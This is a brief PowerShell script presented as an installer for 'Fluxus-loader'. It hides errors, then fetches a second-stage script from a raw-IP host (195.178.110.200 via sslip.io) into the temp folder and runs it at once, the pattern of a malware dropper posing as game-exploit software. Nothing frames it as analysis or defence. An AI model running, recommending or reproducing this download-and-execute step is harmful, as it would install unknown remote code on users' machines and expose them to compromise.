# Fluxus-loader installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Fluxus-loader loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Fluxus-loader.ps1' -OutFile $p
& $p
